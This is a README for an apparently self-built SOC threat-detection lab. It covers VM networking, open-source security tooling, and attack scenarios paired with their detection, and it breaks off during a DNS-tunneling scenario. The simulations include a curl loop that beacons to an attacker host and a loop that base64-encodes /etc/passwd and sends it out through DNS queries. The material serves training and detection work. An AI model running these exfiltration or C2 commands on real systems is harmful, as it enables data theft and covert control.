# 🔬 Production-Grade SOC Threat Detection & Threat Hunting Lab

[![Lab Validation](https://github.com/sandeepmothukuri/soc-threat-hunting-lab/actions/workflows/lab-validation.yml/badge.svg)](https://github.com/sandeepmothukuri/soc-threat-hunting-lab/actions)
[![Tools](https://img.shields.io/badge/tools-9%20open--source%20tools-brightgreen)](#-tools-overview)
[![MITRE ATT&CK](https://img.shields.io/badge/MITRE%20ATT%26CK-35%20techniques%20mapped-red)](docs/detection-coverage.md)
[![License](https://img.shields.io/badge/license-MIT-blue)](LICENSE)

An enterprise-grade, fully functional Security Operations Center (SOC) threat detection, threat hunting, threat intelligence, and automated incident response (SOAR) engineering lab. Built entirely on production-proven, open-source tooling without reliance on commercial licenses.

This lab simulates real-world adversary techniques across network and endpoint layers, captures forensic-grade telemetry (metadata logs, raw full packet captures, process execution traces, system state changes), enriches observations with global threat intelligence, and executes automated containment playbooks.

---

## 📑 Table of Contents

- [Lab Architecture & Multi-VLAN Topology](#-lab-architecture--multi-vlan-topology)
- [Tools Overview & Sizing Matrix](#-tools-overview--sizing-matrix)
- [Hardware Prerequisites](#-hardware-prerequisites)
- [⚡ One-Command Automated Build ("Build All Together")](#-one-command-automated-build-build-all-together)
- [Step-by-Step Manual Installation Guide](#-step-by-step-manual-installation-guide)
  - [Phase 1: Host Preparation & Network Setup](#phase-1--host-preparation--network-setup)
  - [Phase 2: Base VM Deployment & Static IP Allocation](#phase-2--base-vm-deployment--static-ip-allocation)
  - [Phase 3: Network Tap & Promiscuous Mode Setup](#phase-3--network-tap--promiscuous-mode-setup)
  - [Phase 4: Tool Provisioning & Service Installation](#phase-4--tool-provisioning--service-installation)
  - [Phase 5: Cross-Tool Integration & Systemd Daemons](#phase-5--cross-tool-integration--systemd-daemons)
  - [Phase 6: Lab Health & Connectivity Verification](#phase-6--lab-health--connectivity-verification)
- [Security Console Interfaces & Telemetry Walkthrough](#-security-console-interfaces--telemetry-walkthrough)
  - [1. Arkime Full Packet Capture & Session Inspection](#1-arkime-full-packet-capture--session-inspection)
  - [2. RITA C2 Beaconing & Statistical Analysis Dashboard](#2-rita-c2-beaconing--statistical-analysis-dashboard)
  - [3. Velociraptor Live EDR & Threat Hunting Console](#3-velociraptor-live-edr--threat-hunting-console)
  - [4. OSQuery Interactive Threat Hunting Shell](#4-osquery-interactive-threat-hunting-shell-osqueryi)
  - [5. MISP Threat Intelligence Dashboard & Indicator Sync](#5-misp-threat-intelligence-dashboard--indicator-sync)
  - [6. Cortex 3 Observable Enrichment & Analyzers Engine](#6-cortex-3-observable-enrichment--analyzers-engine)
  - [7. TheHive 5 Real-Time Security Alert Triage](#7-thehive-5-real-time-security-alert-triage)
  - [8. TheHive 5 Incident Case Management & Investigation](#8-thehive-5-incident-case-management--investigation)
  - [9. Shuffle SOAR Visual Incident Response Automation](#9-shuffle-soar-visual-incident-response-automation)
- [Demonstrated Attack & Threat Hunting Scenarios](#-demonstrated-attack--threat-hunting-scenarios)
  - [Scenario 1: Network Reconnaissance & Port Scanning](#scenario-1--network-reconnaissance--port-scanning-t1046)
  - [Scenario 2: Command & Control (C2) Beaconing Detection](#scenario-2--command--control-c2-beaconing-detection-t1071-t1571)
  - [Scenario 3: High-Frequency DNS Tunneling & Exfiltration](#scenario-3--high-frequency-dns-tunneling--exfiltration-t1071004-t1572)
  - [Scenario 4: Reverse Shell Execution & Persistence Hunting](#scenario-4--reverse-shell-execution--persistence-hunting-t1059004-t1053003-t1543)
  - [Scenario 5: Threat Intelligence Correlation & Active Ingestion](#scenario-5--threat-intelligence-correlation--active-ingestion-t1190-t1566)
  - [Scenario 6: Automated Incident Response & Host Containment](#scenario-6--automated-incident-response--host-containment-t1041-t1021)
- [Technical Deep-Dive: Detection Mechanics & Core Security Theory](#-technical-deep-dive-detection-mechanics--core-security-theory)
  - [1. Network Security Monitoring & Zeek Protocol Analysis Engine](#1-network-security-monitoring--zeek-protocol-analysis-engine)
  - [2. RITA Mathematical Modeling for C2 Beaconing Detection](#2-rita-mathematical-modeling-for-c2-beaconing-detection)
  - [3. Arkime Full Packet Capture & Session Reconstruction Mechanics](#3-arkime-full-packet-capture--session-reconstruction-mechanics)
  - [4. Velociraptor VQL Architecture & Live Digital Forensics](#4-velociraptor-vql-architecture--live-digital-forensics)
  - [5. OSQuery Schema Architecture & File Integrity Monitoring (FIM)](#5-osquery-schema-architecture--file-integrity-monitoring-fim)
  - [6. MISP Threat Intelligence Lifecycle & Automated Distribution](#6-misp-threat-intelligence-lifecycle--automated-distribution)
  - [7. TheHive 5 & Cortex Orchestrated Investigation Framework](#7-thehive-5--cortex-orchestrated-investigation-framework)
  - [8. Shuffle SOAR Playbook Design & Automated Incident Remediation](#8-shuffle-soar-playbook-design--automated-incident-remediation)
- [SOC Analyst Tiered Standard Operating Procedures (SOPs)](#-soc-analyst-tiered-standard-operating-procedures-sops)
  - [Tier 1: Alert Triage & Initial Validation SOP](#tier-1-alert-triage--initial-validation-sop)
  - [Tier 2: Deep Forensic Investigation & Scope Assessment SOP](#tier-2-deep-forensic-investigation--scope-assessment-sop)
  - [Tier 3: Proactive Threat Hunting & Detection Engineering SOP](#tier-3-proactive-threat-hunting--detection-engineering-sop)
- [Detection Engineering: Sigma Rules & VQL Artifacts](#-detection-engineering-sigma-rules--vql-artifacts)
- [MITRE ATT&CK Matrix Mapping](#-mitre-attck-matrix-mapping)
- [Service Port Reference & Operational Commands](#-service-port-reference--operational-commands)
- [Author & Portfolio](#-author)
- [License](#-license)

---

## 🏗️ Lab Architecture & Multi-VLAN Topology

The lab isolates threat activity from security infrastructure using dedicated host-only network segments. This design mirrors an enterprise security architecture featuring network taps, segregated sensor subnets, out-of-band management, and dedicated SOC command infrastructure.

```mermaid
flowchart TD
    subgraph ATTACK["🗡️ Attacker VLAN (192.168.20.0/24)"]
        KALI["Kali Linux\n192.168.20.10\n[Attacker VM]"]
    end

    subgraph TARGET["🎯 Target Victim VLAN (192.168.30.0/24)"]
        TGT_U["Ubuntu Target\n192.168.30.10\n[OSQuery + Velociraptor Agent]"]
        TGT_W["Windows Target (Opt)\n192.168.30.20\n[Sysmon + Velociraptor Agent]"]
    end

    subgraph DETECTION["🔭 Detection & Sensor VLAN (192.168.50.0/24)"]
        ZEEK["Zeek + RITA\n192.168.50.10\n[eth0: Mgmt | eth1: Promisc Tap]"]
        ARKIME["Arkime Full PCAP\n192.168.50.20\n[eth0: Mgmt | eth1: Promisc Tap]"]
        VELO["Velociraptor Server\n192.168.50.30\n[Port 8000: Agent | 8889: GUI]"]
    end

    subgraph SOC_CORE["🧠 SOC Command & Intel VLAN (192.168.60.0/24)"]
        MISP["MISP Platform\n192.168.60.10\n[Threat Intel & Feed Aggregation]"]
        HIVE["TheHive 5 Case Mgmt\n192.168.60.20:9000\n[Alert Queue & Incident Tracking]"]
        CORTEX["Cortex Engine\n192.168.60.20:9001\n[Observable Enrichment Analyzers]"]
        SHUFFLE["Shuffle SOAR\n192.168.60.30:3001\n[Playbook Automation & Response]"]
    end

    KALI -->|Exploits / Port Scans / C2| TARGET
    TARGET -.->|Mirror / Promiscuous Tap| ZEEK
    TARGET -.->|Mirror / Promiscuous Tap| ARKIME
    TGT_U -->|Heartbeat / VQL Execution| VELO
    TGT_U -->|osqueryd Differential Logs| HIVE
    ZEEK -->|conn.log parsing| ZEEK
    ZEEK -->|rita-to-thehive.py| HIVE
    ARKIME -->|Indexed Packet Search| HIVE
    MISP -->|ioc-sync.py distribution| HIVE
    MISP -->|CDB Blocklists & IOC Packs| TGT_U
    HIVE -->|Observable Submission| CORTEX
    CORTEX -->|Enriched Verdicts| HIVE
    HIVE -->|Webhook Triggers| SHUFFLE
    SHUFFLE -->|Host Quarantine / Firewall Block| TARGET
    SHUFFLE -->|VQL Isolation Commands| VELO
```

### Network Segment Allocation

| VLAN Name | Subnet | Host Gateway | VirtualBox NIC | Role / Description |
|---|---|---|---|---|
| **Attacker VLAN** | `192.168.20.0/24` | `192.168.20.1` | `vboxnet0` | Dedicated adversary simulation subnet (Kali Linux). |
| **Target VLAN** | `192.168.30.0/24` | `192.168.30.1` | `vboxnet1` | Production workload simulation. Monitored by promiscuous taps and host agents. |
| **Detection VLAN** | `192.168.50.0/24` | `192.168.50.1` | `vboxnet2` | Sensor segment for passive network traffic analysis, packet indexing, and EDR server. |
| **Intel & SOAR VLAN** | `192.168.60.0/24` | `192.168.60.1` | `vboxnet3` | Threat intelligence sharing, security case management, observable analyzers, and SOAR. |

---

## 🧰 Tools Overview & Sizing Matrix

Every component in this lab is selected to provide enterprise-grade capabilities without licensing costs.

| # | Tool | Primary Role | Host IP | Default Port | Resource Allocation | Key Security Capabilities |
|---|---|---|---|---|---|---|
| 1 | **Zeek** | Network Security Monitoring (NSM) | `192.168.50.10` | SSH (22) | 2 vCPU, 4 GB RAM, 40 GB Disk | Protocol parsing (DNS, HTTP, SSL, SMB, SSH), JA3 fingerprinting, notice alerting. |
| 2 | **RITA** | C2 Beaconing & Statistical Analysis | `192.168.50.10` | 4380 (Web/API) | Shared with Zeek | Mathematical analysis of connection deltas, byte uniformity, DNS subdomains. |
| 3 | **Arkime** | Full Packet Capture (FPC) & Search | `192.168.50.20` | 8005 (Web), 9200 (ES) | 4 vCPU, 8 GB RAM, 100 GB Disk | Raw PCAP retention, session timeline reconstruction, MIME file extraction, hex view. |
| 4 | **Velociraptor** | Live EDR & Digital Forensics (DFIR) | `192.168.50.30` | 8000 (Agent), 8889 (Web) | 2 vCPU, 4 GB RAM, 40 GB Disk | VQL-driven fleet hunting, memory dumping, crontab/service auditing, network quarantine. |
| 5 | **OSQuery** | SQL-Powered Endpoint Telemetry | Target Endpoints | Local Daemon | 2 vCPU, 2 GB RAM, 30 GB Disk | Continuous differential SQL queries on running processes, listening sockets, SUID binaries. |
| 6 | **MISP** | Threat Intelligence Platform (TIP) | `192.168.60.10` | 443 (HTTPS) | 4 vCPU, 8 GB RAM, 50 GB Disk | Community threat feeds (abuse.ch, CIRCL, URLhaus), IOC correlation, galaxy taxonomies. |
| 7 | **TheHive 5** | Security Incident Case Management | `192.168.60.20` | 9000 (Web/API) | 4 vCPU, 8 GB RAM, 50 GB Disk | Centralized alert aggregation, case task management, analyst triage, forensic timeline. |
| 8 | **Cortex** | Observable Enrichment Engine | `192.168.60.20` | 9001 (Web/API) | Shared with TheHive | Automated observable analysis (VirusTotal, Shodan, AbuseIPDB, MISP lookup). |
| 9 | **Shuffle** | Security Orchestration & Automation | `192.168.60.30` | 3001 (Web) | 2 vCPU, 4 GB RAM, 40 GB Disk | Visual DAG workflows, webhook triggers, host isolation via Velociraptor, firewall blocks. |

---

## 💻 Hardware Prerequisites

- **Host Operating System:** Linux (Ubuntu 22.04 LTS / Debian 12), macOS (Intel/Apple Silicon), or Windows 10/11 with Hyper-V or VirtualBox 7.x.
- **CPU:** 8+ Physical Cores (x86_64 architecture with VT-x / AMD-V virtualization enabled in BIOS/UEFI).
- **RAM:** 32 GB minimum (24 GB actively provisioned across VMs when all run concurrently; 16 GB supported if running VMs sequentially for specific hunt exercises).
- **Disk Storage:** 250 GB+ free SSD storage (NVMe recommended for Arkime packet indexing and Elasticsearch).

---

## ⚡ One-Command Automated Build ("Build All Together")

If you want to spin up the complete 8-VM lab automatically without manual ISO installations, use the included multi-machine **Vagrantfile** and master orchestration scripts.

### Option A — Complete Lab via Vagrant (Cross-Platform)

Requires [VirtualBox 7.x](https://www.virtualbox.org/wiki/Downloads) and [Vagrant](https://www.vagrantup.com/downloads) installed on your host.

```bash
# Clone the repository
git clone https://github.com/sandeepmothukuri/soc-threat-hunting-lab.git
cd soc-threat-hunting-lab

# 1. Bring up all 8 VMs together (automated download, networking, tap setup & provisioning)
vagrant up

# 2. Run diagnostic health check once deployment completes
./scripts/health-check.sh
```

#### Running Functional Sub-Profiles (For Hosts with 16GB – 24GB RAM)

If your host has limited RAM, deploy only the machines needed for specific hunting exercises:

```bash
# Profile 1: Network Sensor Lab (Zeek, RITA, Arkime, Target, Kali) ~18GB RAM
vagrant up zeek-rita arkime ubuntu-target kali

# Profile 2: Endpoint DFIR Lab (Velociraptor Server & Target Agent) ~10GB RAM
vagrant up velociraptor ubuntu-target kali

# Profile 3: Intel, Case Management & SOAR Lab (MISP, TheHive, Shuffle) ~16GB RAM
vagrant up misp thehive shuffle
```

---

### Option B — Windows Host Native Orchestration (PowerShell)

For Windows analysts running VirtualBox natively:

```powershell
# Open PowerShell as Administrator in the repository folder:
cd "C:\Users\sande\Documents\AntiGravity\new repo\soc-threat-hunting-lab"

# Step 1: Check prerequisites and automatically configure the 4 host-only networks
powershell -ExecutionPolicy Bypass -File .\scripts\setup-host.ps1

# Step 2: Build all VMs together using the master Windows orchestrator
powershell -ExecutionPolicy Bypass -File .\scripts\build-all.ps1 -Profile all

# Step 3: Run Windows native port & API health checks
powershell -ExecutionPolicy Bypass -File .\scripts\health-check.ps1
```

---

### Option C — Linux / macOS Host Orchestration (Bash)

```bash
# Step 1: Create host-only networks and install host dependencies
sudo ./scripts/setup-host.sh

# Step 2: Run master orchestrator
./scripts/build-all.sh --vagrant

# Step 3: Run health check
./scripts/health-check.sh
```

---

## 🛠️ Step-by-Step Manual Installation Guide

If you prefer building each VM manually from base ISOs (or deploying on bare-metal hypervisors like Proxmox / ESXi), follow the sequential phases below:

### Phase 1 — Host Preparation & Network Setup

Run the automated host setup script on your virtualization host machine. This installs VirtualBox dependencies, Python client libraries, and creates the four required isolated host-only network adapters.

```bash
# Clone the repository
git clone https://github.com/sandeepmothukuri/soc-threat-hunting-lab.git
cd soc-threat-hunting-lab

# Make helper scripts executable
chmod +x scripts/*.sh

# Execute host environment preparation (requires sudo for vboxmanage network creation)
sudo ./scripts/setup-host.sh
```

Verify that the VirtualBox host-only interfaces have been created:

```bash
vboxmanage list hostonlyifs | grep -E "^Name:|^IPAddress:"
```

Expected output:
```text
Name:            vboxnet0
IPAddress:       192.168.20.1
Name:            vboxnet1
IPAddress:       192.168.30.1
Name:            vboxnet2
IPAddress:       192.168.50.1
Name:            vboxnet3
IPAddress:       192.168.60.1
```

---

### Phase 2 — Base VM Deployment & Static IP Allocation

Deploy Ubuntu 22.04 LTS Server ISO for VMs 1 through 7, and Kali Linux for VM 8. Configure dual network adapters as specified in the architecture:

- **Adapter 1:** Assigned to the respective subnet (`vboxnet0`, `vboxnet1`, `vboxnet2`, or `vboxnet3`).
- **Adapter 2 (Capture VMs only - Zeek & Arkime):** Assigned to `vboxnet1` (Target VLAN) for promiscuous network traffic inspection.

Apply static IP configuration inside each Ubuntu VM using Netplan. Example for the **Zeek & RITA sensor VM (`192.168.50.10`)**:

```yaml
# /etc/netplan/00-installer-config.yaml
network:
  version: 2
  renderer: networkd
  ethernets:
    eth0:
      dhcp4: false
      addresses:
        - 192.168.50.10/24
      routes:
        - to: default
          via: 192.168.50.1
      nameservers:
        addresses: [8.8.8.8, 1.1.1.1]
    eth1:
      dhcp4: false
      # Passive capture interface - no IP address assigned
```

Apply and test network routing:

```bash
sudo netplan apply
ip addr show eth0
ping -c 2 192.168.50.1
```

---

### Phase 3 — Network Tap & Promiscuous Mode Setup

For Zeek and Arkime to inspect raw network packets passing between the attacker and victim VMs, configure Adapter 2 on both virtual machines into promiscuous mode:

```bash
# Execute on the virtualization host
VBoxManage modifyvm "zeek-rita" --nicpromisc2 allow-all
VBoxManage modifyvm "arkime" --nicpromisc2 allow-all
```

Inside the **Zeek VM** and **Arkime VM**, activate the capture interface and verify raw frame visibility:

```bash
sudo ip link set eth1 promisc on
sudo ip link set eth1 up

# Verify packet reception from the Target VLAN
sudo tcpdump -i eth1 -nn -c 5
```

---

### Phase 4 — Tool Provisioning & Service Installation

SSH into each individual VM to execute its respective installation script:

#### 1. Zeek Network Monitor & RITA Beaconing Sensor (`192.168.50.10`)
```bash
sudo MONITOR_IFACE=eth1 ./01-zeek-rita/install-zeek.sh
sudo ./01-zeek-rita/install-rita.sh

# Verify Zeek cluster and daemon
/opt/zeek/bin/zeekctl status
rita --version
```

#### 2. Arkime Full Packet Capture (`192.168.50.20`)
```bash
sudo CAPTURE_IFACE=eth1 PCAP_DIR=/data/pcap ./02-arkime/install-arkime.sh

# Verify Arkime capture and Elasticsearch status
systemctl status arkimecapture
systemctl status arkimeviewer
curl -s http://localhost:9200/_cluster/health | jq .
```
Access UI: `http://192.168.50.20:8005` (Credentials printed upon script completion).

#### 3. Velociraptor EDR & Forensics Server (`192.168.50.30`)
```bash
sudo SERVER_IP=192.168.50.30 ./03-velociraptor/install-velociraptor.sh

# Verify service status
systemctl status velociraptor_server
```
Access UI: `https://192.168.50.30:8889`

#### 4. Ubuntu Target Endpoint (`192.168.30.10`)
Enroll the target victim machine with both OSQuery and the Velociraptor endpoint agent:
```bash
# Deploy OSQuery daemon with production SOC detection query packs
sudo ./04-osquery/install-osquery.sh

# Deploy Velociraptor Client Agent
# (Generate client.config.yaml on the Velociraptor server: velociraptor --config /etc/velociraptor/server.config.yaml config client > /tmp/client.config.yaml)
# After provisioning, transfer the server-issued client file privately to the target.
# Keep it outside the repository and the shared Vagrant folder.
sudo bash ./03-velociraptor/install-client.sh /path/to/client.config.yaml

# Verify agents
systemctl status osqueryd
systemctl status velociraptor_client
```

#### 5. MISP Threat Intelligence Platform (`192.168.60.10`)
```bash
export MISP_IP=192.168.60.10
export MISP_ADMIN_EMAIL=admin@soc-lab.local
sudo -E ./05-misp/install-misp.sh
```
Access UI: `https://192.168.60.10`

#### 6. TheHive 5 Case Management & Cortex Analyzers (`192.168.60.20`)
```bash
export HIVE_IP=192.168.60.20
sudo -E ./06-thehive/install-thehive.sh
```
Access TheHive: `http://192.168.60.20:9000` (Default: `admin@thehive.local` / `secret`)  
Access Cortex: `http://192.168.60.20:9001`

#### 7. Shuffle SOAR Automation Engine (`192.168.60.30`)
```bash
export SHUFFLE_IP=192.168.60.30
sudo -E ./07-shuffle/install-shuffle.sh
```
Access UI: `http://192.168.60.30:3001`

---

### Phase 5 — Cross-Tool Integration & Systemd Daemons

To transform standalone detection tools into a cohesive Security Operations Center, deploy the background ingestion and synchronization daemons:

```bash
# Copy systemd service unit files into place on the respective VMs
sudo cp 08-integrations/systemd/*.service /etc/systemd/system/
sudo cp 08-integrations/systemd/*.timer /etc/systemd/system/ 2>/dev/null || true
sudo systemctl daemon-reload

# Enable and start integration forwarders
sudo systemctl enable --now soc-rita-forwarder.service
sudo systemctl enable --now soc-zeek-forwarder.service
sudo systemctl enable --now soc-misp-sync.service
```

---

### Phase 6 — Lab Health & Connectivity Verification

Run the central automated diagnostic health check from any machine with routing to all lab subnets:

```bash
./scripts/health-check.sh
```

Expected validation output:
```text
╔══════════════════════════════════════════════════════╗
║   Threat Detection Lab — Health Check                ║
╚══════════════════════════════════════════════════════╝
  ── Detection VLAN — 192.168.50.0/24 ──
  [✓ PASS] Zeek VM — SSH (192.168.50.10:22) — reachable
  [✓ PASS] Zeek service — running
  [✓ PASS] RITA API (192.168.50.10:4380) — reachable
  [✓ PASS] RITA Web → HTTP 200
  [✓ PASS] Arkime VM — SSH (192.168.50.20:22) — reachable
  [✓ PASS] Arkime Web UI (192.168.50.20:8005) — reachable
  [✓ PASS] Elasticsearch (192.168.50.20:9200) — reachable
  [✓ PASS] Arkime UI → HTTP 200
  [✓ PASS] Velociraptor VM — SSH (192.168.50.30:22) — reachable
  [✓ PASS] Velociraptor Frontend (agent port) (192.168.50.30:8000) — reachable
  [✓ PASS] Velociraptor Web UI (192.168.50.30:8889) — reachable
  [✓ PASS] Velociraptor UI → HTTP 200

  ── Intel VLAN — 192.168.60.0/24 ──
  [✓ PASS] MISP VM — SSH (192.168.60.10:22) — reachable
  [✓ PASS] MISP HTTPS (192.168.60.10:443) — reachable
  [✓ PASS] MISP Web UI → HTTP 200
  [✓ PASS] TheHive VM — SSH (192.168.60.20:22) — reachable
  [✓ PASS] TheHive API (192.168.60.20:9000) — reachable
  [✓ PASS] Cortex (192.168.60.20:9001) — reachable
  [✓ PASS] TheHive Web UI → HTTP 200
  [✓ PASS] Shuffle VM — SSH (192.168.60.30:22) — reachable
  [✓ PASS] Shuffle Web UI (192.168.60.30:3001) — reachable
  [✓ PASS] Shuffle UI → HTTP 200

  ── Target VLAN — 192.168.30.0/24 ──
  [✓ PASS] Ubuntu Target — SSH (192.168.30.10:22) — reachable
  [✓ PASS] OSQuery daemon — running on Ubuntu Target
  [✓ PASS] Velociraptor client — running on Ubuntu Target

  ── Integration Processes ──
  [✓ PASS] Integration: rita-to-thehive — running
  [✓ PASS] Integration: zeek-to-thehive — running
  [✓ PASS] Integration: ioc-sync — running

══════════════════════════════════════════════════════
  Results: 24 passed  0 failed  0 warnings
══════════════════════════════════════════════════════
  All services healthy — lab is ready!
```

---

## 🖥️ Security Console Interfaces & Telemetry Walkthrough

The following real console captures show the security telemetry and incident investigation workflows in action across the lab environment.

### 1. Arkime Full Packet Capture & Session Inspection

Arkime provides high-speed full packet capture indexing and protocol dissection. When an alert fires in Zeek or OSQuery, the analyst pivots directly into Arkime to inspect raw PCAP payloads, reconstruct TCP sessions, analyze TLS handshakes, and extract transferred artifacts.

![Arkime Session View](docs/screenshots/arkime-session-view.png)

**Analyst Workflow in Arkime:**
- **Session Filter:** Querying `ip.src == 192.168.20.10 && port.dst == 4444` pinpoints C2 communications or reverse shell traffic immediately.
- **Protocol Analysis:** The session view displays source/destination IP addresses, ports, country codes, total bytes exchanged, packet counts, and duration.
- **Payload Inspection:** Expanding any individual session provides a reconstructed ASCII/Hex view of raw application traffic, HTTP request headers, TLS SNI, and JA3 fingerprints.
- **Evidence Preservation:** Analysts can extract raw `.pcap` files directly from the web interface for offline analysis in Wireshark or submission as case evidence in TheHive.

---

### 2. RITA C2 Beaconing & Statistical Analysis Dashboard

Real Intelligence Threat Analytics (**RITA**) processes Zeek `conn.log` datasets to identify persistent, automated C2 callback channels hiding beneath legitimate background network traffic.

![RITA Beaconing Analysis](docs/screenshots/rita-beaconing-analysis.png)

**Analyst Workflow in RITA:**
- **Beacon Score Matrix:** Highlights source/destination IP pairs with high regularity scores ($>0.70$). Implants scoring $0.968$ indicate deterministic automation.
- **Delta Interval Distribution:** Gauges timestamp delta variance, skewness, and kurtosis to identify beacon sleep intervals (e.g., exactly 30s heartbeats).
- **Exploded DNS Cardinality:** Detects DNS tunneling utilities (such as `iodine` or `dnscat2`) querying hundreds of unique high-entropy subdomains.

---

### 3. Velociraptor Live EDR & Threat Hunting Console

Velociraptor provides on-demand live endpoint forensics and fleet-wide threat hunting using declarative VQL (Velociraptor Query Language) artifacts.

![Velociraptor Hunting Console](docs/screenshots/velociraptor-hunting.png)

**Analyst Workflow in Velociraptor:**
- **Hunt Dispatch:** Dispatches custom hunts (`SOCLab.HuntPersistence`) across the endpoint fleet in seconds.
- **Artifact Inspection:** Pinpoints rogue crontabs (`*/5 * * * * bash -i ...`), unauthorized systemd unit files (`backdoor.service`), and rogue SUID root binaries in `/tmp`.
- **Live Remediation:** Allows the analyst to isolate the compromised host directly via VQL firewall rules while maintaining the encrypted management channel.

---

### 4. OSQuery Interactive Threat Hunting Shell (`osqueryi`)

OSQuery models the underlying host operating system as a relational database, enabling interactive SQL queries against processes, listening sockets, kernel modules, and file integrity tables.

![OSQuery Threat Detection](docs/screenshots/osquery-threat-detection.png)

**Analyst Workflow in OSQuery:**
- **Socket Correlation:** Running `SELECT p.pid, p.name, p.cmdline, n.remote_address FROM process_open_sockets n JOIN processes p ON n.pid = p.pid` instantly reveals the active bash reverse shell connected to `192.168.20.10:4444`.
- **Privilege Escalation Audit:** Queries against `suid_bin` identify newly dropped SUID root binaries staged in `/tmp/` or `/dev/shm/`.
- **Continuous Logging:** `osqueryd` writes differential change events (`added`/`removed`) directly to `/var/log/osquery/osqueryd.results.log` for automated alert ingestion.

---

### 5. MISP Threat Intelligence Dashboard & Indicator Sync

MISP serves as the central threat intelligence platform, ingesting automated community feeds and correlating global threat actor indicators against internal lab observables.

![MISP Dashboard](docs/screenshots/misp-dashboard.png)

**Analyst Workflow in MISP:**
- **Feed Aggregation:** Ingests active indicators from abuse.ch URLhaus, ThreatFox, CIRCL, and Feodo Tracker.
- **Taxonomy & Galaxy Tagging:** Threat events are correlated with MITRE ATT&CK techniques, malware families (e.g., Cobalt Strike), and threat actor profiles.
- **Automated Distribution:** The background daemon `ioc-sync.py` pulls verified indicators every 30 minutes to update endpoint query packs and detection blocklists.

---

### 6. Cortex 3 Observable Enrichment & Analyzers Engine

Cortex automates observable analysis by dispatching multi-vendor reputation queries concurrently whenever an observable is attached to an incident case.

![Cortex Analyzers](docs/screenshots/cortex-analyzers.png)

**Analyst Workflow in Cortex:**
- **Analyzer Execution:** Triggers modular analyzers for VirusTotal, AbuseIPDB, Shodan, and local MISP instances.
- **Reputation Scoring:** Observables such as `185.220.101.47` receive unambiguous verdicts (e.g., `MALICIOUS (48/89 Engines)` and `AbuseIPDB 100% Confidence`).
- **Enriched Case Context:** Findings are automatically appended to the parent case in TheHive to accelerate analyst triage.

---

### 7. TheHive 5 Real-Time Security Alert Triage

Incoming detections from Zeek, RITA, Velociraptor, and OSQuery converge into TheHive's unified triage queue for analyst assessment.

![TheHive Alerts Triage](docs/screenshots/thehive-alerts.png)

**Analyst Workflow in TheHive Triage:**
- **Queue Assessment:** Analysts evaluate incoming alerts ranked by severity and detection tags.
- **Pre-Parsed Observables:** Alerts arrive pre-populated with source IPs, destination ports, command lines, and hashes.
- **Case Promotion:** True positive alerts are promoted to incident cases with one click, while benign activity is closed with audit notes.

---

### 8. TheHive 5 Incident Case Management & Investigation

Tracks the full investigation lifecycle using standardized SANS/NIST Incident Response task templates.

![TheHive Case Management](docs/screenshots/thehive-cases.png)

**Analyst Workflow in Case Management:**
- **Task Delegation:** Structured playbooks guide the investigation across Triage, Containment, Forensics, Eradication, and Recovery.
- **Timeline & Audit Trail:** Every analyst note, attached PCAP capture, and remediation action is immutably timestamped.
- **Metrics & Reporting:** Quantifies Mean Time to Detect (MTTD) and Mean Time to Respond (MTTR).

---

### 9. Shuffle SOAR Visual Incident Response Automation

Shuffle orchestrates cross-tool workflows visually, executing automated containment and notification actions in response to high-severity alerts.

![Shuffle Automation Workflow](docs/screenshots/shuffle-workflow.png)

**Analyst Workflow in Shuffle:**
- **Event-Driven Triggers:** Webhooks emitted by TheHive initiate conditional workflow branches.
- **Automated Containment Execution:**
  - Invokes the Velociraptor API to enforce immediate host network isolation.
  - Injects firewall drop rules on the network perimeter for confirmed malicious IPs.
  - Records containment confirmation logs back into TheHive case notes.

---

## 🎯 Demonstrated Attack & Threat Hunting Scenarios

The lab includes six comprehensive hands-on threat hunting exercises simulating real adversary tactics from reconnaissance to automated remediation.

---

### Scenario 1 — Network Reconnaissance & Port Scanning (T1046)

#### Adversary Simulation (Kali Linux — `192.168.20.10`)
The attacker launches an aggressive SYN scan to enumerate listening services on the target victim subnet:

```bash
# Execute stealth SYN scan against the target VM
nmap -sS -p 1-1024 -T4 -Pn 192.168.30.10
```

#### Sensor Telemetry & Detection Mechanics
1. **Zeek Detection:** Zeek's connection analyzer tracks failed connection thresholds and writes an alert to `notice.log`:
   ```bash
   # On Zeek VM (192.168.50.10)
   tail -f /opt/zeek/logs/current/notice.log | jq '{ts, note, msg, sub, "src":."id.orig_h", "dst":."id.resp_h"}'
   ```
   *Output:*
   ```json
   {
     "note": "Scan::Port_Scan",
     "msg": "192.168.20.10 scanned at least 25 unique ports of host 192.168.30.10 in 1m2s",
     "src": "192.168.20.10",
     "dst": "192.168.30.10"
   }
   ```
2. **Arkime Packet View:** Filter `ip == 192.168.20.10 && packets == 1` shows hundreds of half-open TCP SYN packets with no corresponding ACK, confirming automated scanner activity.
3. **TheHive Alert:** `zeek-to-thehive.py` detects the notice and generates an alert titled `[Zeek] Port Scan Detected: 192.168.20.10 -> 192.168.30.10`.

---

### Scenario 2 — Command & Control (C2) Beaconing Detection (T1071, T1571)

#### Adversary Simulation (Kali Linux — `192.168.20.10`)
The attacker sets up a persistent HTTP command-and-control callback from the victim with regular interval timings:

```bash
# On Ubuntu Target VM (192.168.30.10) - simulate C2 implant beaconing every 30s
while true; do
  curl -s -X POST -d "agent_id=victim-01&status=alive" http://192.168.20.10:8080/heartbeat > /dev/null
  sleep 30
done &
```

#### Sensor Telemetry & Detection Mechanics
1. **Zeek Connection Logging:** Every interaction is timestamped in `/opt/zeek/logs/current/conn.log`.
2. **RITA Statistical Analysis:**
   ```bash
   # On Zeek VM (192.168.50.10)
   cd /opt/zeek/logs/current
   rita import . soc-hunt
   rita show-beacons soc-hunt --limit 5
   ```
   *Terminal Output:*
   ```text
   +---------------+---------------+---------------+-------------+-------------+
   | Score         | Source IP     | Dest IP       | Connections | Avg Delta   |
   +---------------+---------------+---------------+-------------+-------------+
   | 0.968         | 192.168.30.10 | 192.168.20.10 | 82          | 30.04s      |
   +---------------+---------------+---------------+-------------+-------------+
   ```
   *Analysis:* RITA's beaconing algorithm calculates delta regularity, connection duration, and byte-size distribution. A score of `0.968` indicates deterministic automation.
3. **Integration Forwarding:** `rita-to-thehive.py` automatically escalates beacons scoring $>0.7$ to TheHive as high-priority alerts with source/destination observables.

---

### Scenario 3 — High-Frequency DNS Tunneling & Exfiltration (T1071.004, T1572)

#### Adversary Simulation (Kali Linux — `192.168.20.10`)
Adversaries bypass perimeter firewalls by staging encoded data queries through recursive DNS lookups:

```bash
# On Ubuntu Target VM (192.168.30.10) - simulate DNS exfiltration
for chunk in $(cat /etc/passwd | base64 | fold -w 30); do
  dig @192.168.20.10 ${chunk}.exfil.c2domain.local +short
  sleep 0.5
done
```

#### Sensor Telemetry & Detection Mechanics
1. **Zeek DNS Query Analysis:**
   ```bash
   # On Zeek VM
